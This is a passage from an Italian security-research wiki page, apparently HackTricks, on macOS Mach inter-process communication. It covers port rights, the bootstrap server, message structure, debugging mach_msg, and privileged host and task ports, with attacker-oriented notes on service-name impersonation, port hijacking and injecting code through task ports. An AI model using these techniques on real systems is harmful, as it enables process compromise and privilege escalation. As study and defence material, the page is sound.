# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC - Comunicazione tra processi

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Messaggistica Mach tramite porte

### <span class="translation-source-anchor" id="basic-information"></span>Informazioni di base

Mach usa i **task** come **unità più piccola** per la condivisione delle risorse e ogni task può contenere **più thread**. Questi **task e thread corrispondono rispettivamente, uno a uno, ai processi e ai thread POSIX**.

La comunicazione tra task avviene tramite l’IPC (Inter-Process Communication) di Mach, utilizzando canali di comunicazione unidirezionali. **I messaggi vengono trasferiti tra le porte**, che funzionano in un certo senso come **code di messaggi** gestite dal kernel.

Una **porta** è l’elemento **fondamentale** dell’IPC di Mach. Può essere utilizzata per **inviare e ricevere** messaggi.

Ogni processo ha una **tabella IPC**, nella quale è possibile trovare le **porte Mach del processo**. Il nome di una porta Mach è in realtà un numero (un puntatore all’oggetto del kernel).

Un processo può anche inviare il nome di una porta con alcuni diritti **a un task diverso** e il kernel farà comparire questa voce nella **tabella IPC dell’altro task**.

### <span class="translation-source-anchor" id="port-rights"></span>Diritti delle porte

I diritti delle porte, che definiscono le operazioni che un task può eseguire, sono fondamentali per questa comunicazione. I possibili **diritti delle porte** sono ([definizioni disponibili qui](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Diritto di ricezione**, che consente di ricevere i messaggi inviati alla porta. Le porte Mach sono code MPSC (multiple-producer, single-consumer), il che significa che nell’intero sistema può esserci **un solo diritto di ricezione per ogni porta** (a differenza delle pipe, in cui più processi possono avere tutti descrittori di file per l’estremità di lettura di una pipe).
  - Un **task con il diritto di ricezione** può ricevere messaggi e **creare diritti di invio**, che gli consentono di inviare messaggi. In origine, solo il **task proprietario ha il diritto di ricezione sulla por**ta.
  - Se il proprietario del diritto di ricezione **termina** o lo elimina, il **diritto di invio diventa inutilizzabile (nome morto).**
- **Diritto di invio**, che consente di inviare messaggi alla porta.
  - Il diritto di invio può essere **clonato**, quindi un task che possiede un diritto di invio può clonarlo e **concederlo a un terzo task**.
  - Si noti che anche i **diritti delle porte** possono essere **trasferiti** tramite i messaggi Mach.
- **Diritto di invio una tantum**, che consente di inviare un messaggio alla porta, dopodiché scompare.
  - Questo diritto **non può** essere **clonato**, ma può essere **trasferito**.
- **Diritto di insieme di porte**, che indica un _insieme di porte_ anziché una singola porta. Prelevare un messaggio da un insieme di porte significa prelevare un messaggio da una delle porte che contiene. Gli insiemi di porte possono essere usati per ascoltare contemporaneamente su più porte, in modo molto simile a `select`/`poll`/`epoll`/`kqueue` in Unix.
- **Nome morto**, che non è un vero diritto di porta, ma solo un segnaposto. Quando una porta viene distrutta, tutti i diritti esistenti sulla porta diventano nomi morti.

**I task possono trasferire ad altri i diritti SEND**, consentendo loro di inviare messaggi di risposta. Anche i **diritti SEND possono essere clonati, così un task può duplicare il diritto e concederlo a un terzo task**. Questo, insieme a un processo intermediario noto come **server bootstrap**, consente una comunicazione efficace tra i task.

### <span class="translation-source-anchor" id="file-ports"></span>Porte di file

Le porte di file consentono di incapsulare i descrittori di file nelle porte Mach (usando i diritti delle porte Mach). È possibile creare un `fileport` da un dato descrittore di file con `fileport_makeport` e creare un descrittore di file da un `fileport` con `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>Stabilire una comunicazione

Come menzionato in precedenza, è possibile inviare diritti usando i messaggi Mach; tuttavia, **non è possibile inviare un diritto se non si possiede già un diritto** per inviare un messaggio Mach. Quindi, come si stabilisce la prima comunicazione?

A questo scopo è coinvolto il **server bootstrap** (**launchd** su Mac), poiché **chiunque può ottenere un diritto SEND per il server bootstrap**; è quindi possibile chiedergli un diritto per inviare un messaggio a un altro processo:

1. Il task **A** crea una **nuova porta**, ottenendone il **diritto RECEIVE**.
2. Il task **A**, titolare del diritto RECEIVE, **genera un diritto SEND per la porta**.
3. Il task **A** stabilisce una **connessione** con il **server bootstrap** e gli **invia il diritto SEND** per la porta che ha generato all’inizio.
   - Ricorda che chiunque può ottenere un diritto SEND per il server bootstrap.
4. Il task A invia al server bootstrap un messaggio `bootstrap_register` per **associare la porta specificata a un nome**, come `com.apple.taska`
5. Il task **B** interagisce con il **server bootstrap** per eseguire una **ricerca bootstrap del nome** del servizio (`bootstrap_lookup`). Affinché il server bootstrap possa rispondere, il task B gli invierà un **diritto SEND per una porta creata in precedenza** all’interno del messaggio di ricerca. Se la ricerca ha esito positivo, il **server duplica il diritto SEND** ricevuto dal task A e **lo trasmette al task B**.
   - Ricorda che chiunque può ottenere un diritto SEND per il server bootstrap.
6. Con questo diritto SEND, il **task B** è in grado di **inviare** un **messaggio** **al task A**.
7. Per una comunicazione bidirezionale, di solito il task **B** genera una nuova porta con un diritto **RECEIVE** e un diritto **SEND**, quindi concede il **diritto SEND al task A** affinché possa inviare messaggi al TASK B (comunicazione bidirezionale).

Il server bootstrap **non può autenticare** il nome del servizio dichiarato da un task. Ciò significa che un **task** potrebbe potenzialmente **impersonare qualsiasi task di sistema**, ad esempio **dichiarando falsamente un nome di servizio di autorizzazione** e approvando poi ogni richiesta.

Apple archivia quindi i **nomi dei servizi forniti dal sistema** in file di configurazione protetti, situati in directory **protette da SIP**: `/System/Library/LaunchDaemons` e `/System/Library/LaunchAgents`. Insieme a ciascun nome di servizio viene archiviato anche il **binario associato**. Il server bootstrap creerà e manterrà un **diritto RECEIVE per ciascuno di questi nomi di servizio**.

Per questi servizi predefiniti, il **processo di ricerca è leggermente diverso**. Quando si cerca un nome di servizio, launchd avvia dinamicamente il servizio. Il nuovo flusso di lavoro è il seguente:

- Il task **B** avvia una **ricerca** bootstrap di un nome di servizio.
- **launchd** verifica se il task è in esecuzione e, se non lo è, lo **avvia**.
- Il task **A** (il servizio) esegue un **check-in bootstrap** (`bootstrap_check_in()`). A questo punto, il server **bootstrap** crea un diritto SEND, lo conserva e **trasferisce il diritto RECEIVE al task A**.
- launchd duplica il **diritto SEND e lo invia al task B**.
- Il task **B** genera una nuova porta con un diritto **RECEIVE** e un diritto **SEND**, quindi concede il **diritto SEND al task A** (il servizio), affinché possa inviare messaggi al TASK B (comunicazione bidirezionale).

Tuttavia, questo processo si applica solo ai task di sistema predefiniti. I task non di sistema continuano a operare come descritto inizialmente, il che potrebbe consentire l’impersonificazione.

> [!CAUTION]
> Pertanto, launchd non dovrebbe mai arrestarsi in modo anomalo, altrimenti si arresterà in modo anomalo l’intero sistema.

### <span class="translation-source-anchor" id="a-mach-message"></span>Un messaggio Mach

[Trovi altre informazioni qui](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

La funzione `mach_msg`, essenzialmente una chiamata di sistema, viene usata per inviare e ricevere messaggi Mach. La funzione richiede che il messaggio da inviare sia passato come argomento iniziale. Questo messaggio deve iniziare con una struttura `mach_msg_header_t`, seguita dal contenuto effettivo del messaggio. La struttura è definita come segue:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

I processi che possiedono un _**diritto di ricezione**_ possono ricevere messaggi su una porta Mach. Al contrario, ai **mittenti** viene concesso un _**diritto di invio**_ o un _**diritto di invio singolo**_. Il diritto di invio singolo serve esclusivamente a inviare un unico messaggio, dopodiché diventa non valido.<sup>[[11]](#references)</sup>

Il campo iniziale **`msgh_bits`** è una bitmap:

- Il primo bit (il più significativo) viene usato per indicare che un messaggio è complesso (maggiori dettagli più avanti)
- Il 3° e il 4° vengono usati dal kernel
- I **5 bit meno significativi del 2° byte** possono essere usati per il **voucher**: un altro tipo di porta per inviare combinazioni chiave/valore.
- I **5 bit meno significativi del 3° byte** possono essere usati per la **porta locale**
- I **5 bit meno significativi del 4° byte** possono essere usati per la **porta remota**

I tipi che possono essere specificati nelle porte voucher, locale e remota sono (da [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Per esempio, `MACH_MSG_TYPE_MAKE_SEND_ONCE` può essere usato per **indicare** che per questa porta deve essere derivato e trasferito un **diritto** **send-once**. È anche possibile specificare `MACH_PORT_NULL` per impedire al destinatario di poter rispondere.

Per ottenere una facile **comunicazione bidirezionale**, un processo può specificare una **porta Mach** nell’**header del messaggio** Mach, chiamata _porta di risposta_ (**`msgh_local_port`**), alla quale il **destinatario** del messaggio può **inviare una risposta**.

> [!TIP]
> Si noti che questo tipo di comunicazione bidirezionale viene usato nei messaggi XPC che prevedono una risposta (`xpc_connection_send_message_with_reply` e `xpc_connection_send_message_with_reply_sync`). Tuttavia, **di solito vengono create porte diverse**, come spiegato in precedenza, per realizzare la comunicazione bidirezionale.

Gli altri campi dell’header del messaggio sono:

- `msgh_size`: la dimensione dell’intero pacchetto.
- `msgh_remote_port`: la porta attraverso la quale viene inviato questo messaggio.
- `msgh_voucher_port`: [voucher Mach](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: l’ID di questo messaggio, interpretato dal destinatario.

> [!CAUTION]
> Si noti che **i messaggi Mach vengono inviati tramite una `mach port`**, un canale di comunicazione con **un solo ricevente** e **più mittenti**, integrato nel kernel Mach. **Più processi** possono **inviare messaggi** a una porta Mach, ma in qualsiasi momento solo **un singolo processo può leggerli**.

I messaggi sono quindi composti dall’header **`mach_msg_header_t`**, seguito dal **corpo** e dal **trailer** (se presente), e possono concedere il permesso di rispondere. In questi casi, il kernel deve solo passare il messaggio da un task all’altro.

Un **trailer** è **un’informazione aggiunta al messaggio dal kernel** (non può essere impostata dall’utente), che può essere richiesta al momento della ricezione del messaggio con i flag `MACH_RCV_TRAILER_<trailer_opt>` (è possibile richiedere informazioni di diverso tipo).

#### <span class="translation-source-anchor" id="complex-messages"></span>Messaggi complessi

Esistono tuttavia altri messaggi più **complessi**, come quelli che trasferiscono diritti aggiuntivi sulle porte o condividono memoria, per i quali il kernel deve anche inviare questi oggetti al destinatario. In questi casi, viene impostato il bit più significativo dell’header `msgh_bits`.

I descrittori che è possibile trasferire sono definiti in [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

In 32 bit, tutti i descrittori sono di 12B e il tipo di descrittore è nell'undicesimo. In 64 bit, le dimensioni variano.

> [!CAUTION]
> Il kernel copierà i descrittori da un task all'altro, ma prima **creerà una copia nella memoria del kernel**. Questa tecnica, nota come "Feng Shui", è stata sfruttata in diversi exploit per fare in modo che il **kernel copi dati nella propria memoria**, facendo sì che un processo invii descrittori a sé stesso. Il processo può quindi ricevere i messaggi (il kernel li libererà).
>
> È anche possibile **inviare diritti su una porta a un processo vulnerabile**: i diritti sulla porta appariranno semplicemente nel processo (anche se non li sta gestendo).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>API delle porte Mac

Si noti che le porte sono associate allo spazio dei nomi del task, quindi per creare o cercare una porta viene consultato anche lo spazio dei nomi del task (per maggiori informazioni, vedere `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Crea** una porta.
  - `mach_port_allocate` può anche creare un **port set**: un diritto di ricezione su un gruppo di porte. Ogni volta che viene ricevuto un messaggio, viene indicata la porta da cui proviene.
- `mach_port_allocate_name`: Cambia il nome della porta (per impostazione predefinita, un intero a 32 bit)
- `mach_port_names`: Ottiene i nomi delle porte di un target
- `mach_port_type`: Ottiene i diritti di un task su un nome
- `mach_port_rename`: Rinomina una porta (come dup2 per gli FD)
- `mach_port_allocate`: Alloca un nuovo RECEIVE, PORT_SET o DEAD_NAME
- `mach_port_insert_right`: Crea un nuovo diritto su una porta per la quale si dispone del diritto RECEIVE
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Funzioni usate per **inviare e ricevere messaggi mach**. La versione overwrite consente di specificare un buffer diverso per la ricezione dei messaggi (l'altra versione riutilizzerà semplicemente lo stesso buffer).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Debug di mach_msg

Poiché le funzioni **`mach_msg`** e **`mach_msg_overwrite`** sono quelle usate per inviare e ricevere messaggi, impostare un breakpoint su di esse consentirebbe di ispezionare i messaggi inviati e ricevuti.

Ad esempio, avvia il debug di una qualsiasi applicazione su cui puoi eseguire il debug: caricherà **`libSystem.B`, che userà questa funzione**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Per ottenere gli argomenti di **`mach_msg`**, controlla i registri. Questi sono gli argomenti (da [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Ottieni i valori dai registri:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Ispeziona l’intestazione del messaggio controllando il primo argomento:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Quel tipo di `mach_msg_bits_t` è molto comune per consentire una risposta.

### <span class="translation-source-anchor" id="enumerazione-delle-porte"></span><span class="translation-source-anchor" id="enumerate-ports"></span>Enumerare le porte

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

Il **name** è il nome predefinito assegnato alla porta (nota come **aumenta** nei primi 3 byte). L’**`ipc-object`** è l’**identificatore** univoco **offuscato** della porta.\
Nota anche come le porte con solo il diritto **`send`** **identificano il proprietario** (nome della porta + pid).\
Nota anche l’uso di **`+`** per indicare **altri task connessi alla stessa porta**.

È anche possibile usare [**procesxp**](https://www.newosxbook.com/tools/procexp.html) per visualizzare anche i **nomi dei servizi registrati** (con SIP disabilitato, poiché è necessario `com.apple.system-task-port`):

```
procesp 1 ports
```

Puoi installare questo strumento su iOS scaricandolo da [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Esempio di codice

Nota come il **mittente** **alloca** una porta, crea un **send right** per il nome `org.darlinghq.example` e lo invia al **server bootstrap**, mentre il mittente ha richiesto il **send right** per quel nome e lo ha usato per **inviare un messaggio**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Porte privilegiate

Alcune porte speciali consentono a un task di **eseguire determinate azioni sensibili o accedere a determinati dati sensibili** quando dispone dei diritti **SEND** su di esse. Queste porte sono interessanti dal punto di vista di un attaccante sia per le loro funzionalità sia per la possibilità di **condividere i diritti SEND tra task**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Porte speciali dell'host

Queste porte sono rappresentate da un numero.

I diritti **SEND** possono essere ottenuti chiamando **`host_get_special_port`**, mentre i diritti **RECEIVE** chiamando **`host_set_special_port`**. Tuttavia, entrambe le chiamate richiedono la porta **`host_priv`**, a cui solo root può accedere. Inoltre, in passato root poteva chiamare **`host_set_special_port`** e dirottare porte arbitrarie, il che consentiva, ad esempio, di aggirare le firme del codice dirottando `HOST_KEXTD_PORT` (ora SIP lo impedisce).

Queste porte sono suddivise in 2 gruppi: le **prime 7 porte sono di proprietà del kernel**: la 1 è `HOST_PORT`, la 2 è `HOST_PRIV_PORT`, la 3 è `HOST_IO_MASTER_PORT` e la 7 è `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Quelle che iniziano **dal** numero **8** sono **di proprietà dei daemon di sistema** e sono dichiarate in [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Porta host**: se un processo ha il privilegio **SEND** su questa porta, può ottenere **informazioni** sul **sistema** chiamando le sue routine, come:
  - `host_processor_info`: ottenere informazioni sul processore
  - `host_info`: ottenere informazioni sull'host
  - `host_virtual_physical_table_info`: tabella delle pagine virtuali/fisiche (richiede MACH_VMDEBUG)
  - `host_statistics`: ottenere statistiche sull'host
  - `mach_memory_info`: ottenere la disposizione della memoria del kernel
- **Porta Host Priv**: un processo con il diritto **SEND** su questa porta può eseguire **azioni privilegiate**, come mostrare i dati di avvio o tentare di caricare un'estensione del kernel. Il **processo deve essere root** per ottenere questo permesso.
  - Inoltre, per poter chiamare l'API **`kext_request`**, sono necessari altri entitlement **`com.apple.private.kext*`**, concessi solo ai binari Apple.
  - Altre routine che possono essere chiamate sono:
    - `host_get_boot_info`: ottenere `machine_boot_info()`
    - `host_priv_statistics`: ottenere statistiche privilegiate
    - `vm_allocate_cpm`: allocare memoria fisica contigua
    - `host_processors`: inviare il diritto alla porta dei processori host
    - `mach_vm_wire`: rendere residente la memoria
  - Poiché **root** può accedere a questo permesso, può chiamare `host_set_[special/exception]_port[s]` per **dirottare porte speciali o di eccezione dell'host**.

È possibile **visualizzare tutte le porte speciali dell'host** eseguendo:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>Porte speciali dei task

Queste porte sono riservate a servizi noti. È possibile ottenerle/impostarle chiamando `task_[get/set]_special_port`. Si trovano in `task_special_ports.h`:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

Da [qui](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[diritto SEND del task stesso]: La porta usata per controllare questo task. Usata per inviare messaggi che influiscono sul task. È la porta restituita da **mach_task_self (vedi Porte dei task più sotto)**.
- **TASK_BOOTSTRAP_PORT**\[diritto SEND bootstrap]: La porta bootstrap del task. Usata per inviare messaggi che richiedono la restituzione di altre porte di servizi di sistema.
- **TASK_HOST_NAME_PORT**\[diritto SEND dell’host stesso]: La porta usata per richiedere informazioni sull’host contenitore. È la porta restituita da **mach_host_self**.
- **TASK_WIRED_LEDGER_PORT**\[diritto SEND del ledger]: La porta che identifica la sorgente da cui questo task preleva la memoria kernel cablata.
- **TASK_PAGED_LEDGER_PORT**\[diritto SEND del ledger]: La porta che identifica la sorgente da cui questo task preleva la memoria gestita predefinita.

### <span class="translation-source-anchor" id="task-ports"></span>Porte dei task

In origine Mach non aveva «processi», ma «task», che erano considerati più simili a contenitori di thread. Quando Mach è stato unito a BSD, **ogni task è stato associato a un processo BSD**. Pertanto, ogni processo BSD ha i dettagli necessari per essere un processo e ogni task Mach ha anche i propri meccanismi interni (a eccezione dell’inesistente pid 0, che è `kernel_task`).

Ci sono due funzioni molto interessanti correlate a questo:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Ottiene un diritto SEND per la porta task del task associato al `pid` specificato e lo assegna al `target_task_port` indicato (che di solito è il task chiamante, che ha usato `mach_task_self()`, ma potrebbe essere una porta SEND su un task diverso).
- `pid_for_task(task, &pid)`: Dato un diritto SEND a un task, individua a quale PID è associato.

Per eseguire azioni all’interno del task, il task aveva bisogno di un diritto `SEND` a sé stesso, richiamando `mach_task_self()` (che usa `task_self_trap` (28)). Con questo permesso, un task può eseguire diverse azioni, come:

- `task_threads`: Ottiene un diritto SEND su tutte le porte task dei thread del task
- `task_info`: Ottiene informazioni su un task
- `task_suspend/resume`: Sospende o riprende un task
- `task_[get/set]_special_port`
- `thread_create`: Crea un thread
- `task_[get/set]_state`: Controlla lo stato del task
- e altre che si possono trovare in [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h)

> [!CAUTION]
> Tieni presente che con un diritto SEND sulla porta task di un **task diverso** è possibile eseguire queste azioni su un altro task.

Inoltre, la porta task è anche la porta **`vm_map`**, che consente a un chiamante di **leggere e manipolare la memoria** all’interno di un task con funzioni come `vm_read()` e `vm_write()`. Ciò significa che un task con diritti SEND sulla porta task di un altro task può **iniettare codice in quel task**.

Ricorda che, poiché **anche il kernel è un task**, se qualcuno riesce a ottenere **permessi SEND** su **`kernel_task`**, potrà far eseguire al kernel qualsiasi cosa (jailbreak).

